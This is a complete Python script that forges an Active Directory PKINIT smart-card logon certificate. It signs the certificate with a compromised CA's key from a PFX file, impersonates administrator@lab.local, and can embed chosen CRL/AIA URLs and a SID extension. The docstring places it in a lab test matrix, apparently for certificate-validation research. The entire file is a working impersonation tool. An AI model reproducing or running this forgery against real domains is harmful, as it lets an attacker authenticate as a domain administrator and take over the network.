#!/usr/bin/env python3
"""forge_leaf.py - build a PKINIT leaf from a CA PFX with explicit CDP/AIA.

Used by the R2 CDP matrix (items 11/42) and the AIA-only chain (item 12).
certipy forge cannot add an AIA extension, which is the point of the AIA cell.

  forge_leaf.py --ca-pfx ca.pfx --upn administrator@lab.local --out leaf.pfx
                [--crl URL] [--aia URL] [--sid S-1-5-21-...]
"""
import argparse
from datetime import datetime, timedelta, timezone

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives.serialization import pkcs12
from cryptography.x509.oid import ExtendedKeyUsageOID, NameOID, ObjectIdentifier

UPN_OID = ObjectIdentifier("1.3.6.1.4.1.311.20.2.3")
SMARTLOGON = ObjectIdentifier("1.3.6.1.4.1.311.20.2.2")
SID_EXT = ObjectIdentifier("1.3.6.1.4.1.311.25.2")
SID_OTHER = ObjectIdentifier("1.3.6.1.4.1.311.25.2.1")


def der_utf8(s):
    b = s.encode()
    return b"\x0c" + bytes([len(b)]) + b


def der_ia5(s):
    b = s.encode()
    return b"\x16" + bytes([len(b)]) + b


def build_sid_ext(sid):
    # SEQUENCE { [0] otherName { OID .25.2.1, [0] EXPLICIT OCTET STRING(ASCII SID) } }
    oid = bytes.fromhex("060a2b0601040182371902" "01")  # OID 1.3.6.1.4.1.311.25.2.1
    inner = b"\x04" + bytes([len(sid)]) + sid.encode()
    other = b"\xa0" + bytes([len(inner)]) + inner
    on = b"\xa0" + bytes([len(oid) + len(other)]) + oid + other
    return b"\x30" + bytes([len(on)]) + on


p = argparse.ArgumentParser()
p.add_argument("--ca-pfx", required=True)
p.add_argument("--ca-pass", default="")
p.add_argument("--upn", default="administrator@lab.local")
p.add_argument("--subject", default="CN=Administrator,CN=Users,DC=lab,DC=local")
p.add_argument("--crl", default=None)
p.add_argument("--aia", default=None)
p.add_argument("--sid", default=None)
p.add_argument("--out", required=True)
p.add_argument("--days", type=int, default=365)
a = p.parse_args()

raw = open(a.ca_pfx, "rb").read()
key, ca_cert, _ = pkcs12.load_key_and_certificates(raw, a.ca_pass.encode() or None)
if key is None or ca_cert is None:
    raise SystemExit("PFX has no key/cert pair")

leaf_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
now = datetime.now(timezone.utc)
subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "Administrator"),
                     x509.NameAttribute(NameOID.ORGANIZATIONAL_UNIT_NAME, "Users"),
                     x509.NameAttribute(NameOID.DOMAIN_COMPONENT, "lab"),
                     x509.NameAttribute(NameOID.DOMAIN_COMPONENT, "local")])
builder = (x509.CertificateBuilder()
           .subject_name(subject)
           .issuer_name(ca_cert.subject)
           .public_key(leaf_key.public_key())
           .serial_number(x509.random_serial_number())
           .not_valid_before(now - timedelta(days=1))
           .not_valid_after(now + timedelta(days=a.days))
           .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True)
           .add_extension(x509.KeyUsage(digital_signature=True, content_commitment=True,
                                        key_encipherment=False, data_encipherment=False,
                                        key_agreement=False, key_cert_sign=False,
                                        crl_sign=False, encipher_only=False,
                                        decipher_only=False), critical=True)
           .add_extension(x509.ExtendedKeyUsage([ExtendedKeyUsageOID.CLIENT_AUTH, SMARTLOGON]), critical=False)
           .add_extension(x509.SubjectAlternativeName([
               x509.OtherName(UPN_OID, der_utf8(a.upn)),
           ]), critical=False)
           .add_extension(x509.SubjectKeyIdentifier.from_public_key(leaf_key.public_key()), critical=False)
           .add_extension(x509.AuthorityKeyIdentifier.from_issuer_public_key(key.public_key()), critical=False))
if a.crl:
    builder = builder.add_extension(x509.CRLDistributionPoints([
        x509.DistributionPoint([x509.UniformResourceIdentifier(a.crl)], None, None, None)]), critical=False)
if a.aia:
    builder = builder.add_extension(x509.AuthorityInformationAccess([
        x509.AccessDescription(x509.oid.AuthorityInformationAccessOID.CA_ISSUERS,
                               x509.UniformResourceIdentifier(a.aia))]), critical=False)
if a.sid:
    builder = builder.add_extension(x509.UnrecognizedExtension(SID_EXT, build_sid_ext(a.sid)), critical=False)

cert = builder.sign(key, hashes.SHA256())
p12 = pkcs12.serialize_key_and_certificates(
    b"r2-leaf", leaf_key, cert, None, serialization.NoEncryption())
open(a.out, "wb").write(p12)
print(f"wrote {a.out}")
print(f"subject={cert.subject.rfc4514_string()} issuer={cert.issuer.rfc4514_string()}")
print("extensions: " + ", ".join(e.oid.dotted_string for e in cert.extensions))
if a.crl:
    print(f"CDP={a.crl}")
if a.aia:
    print(f"AIA={a.aia}")
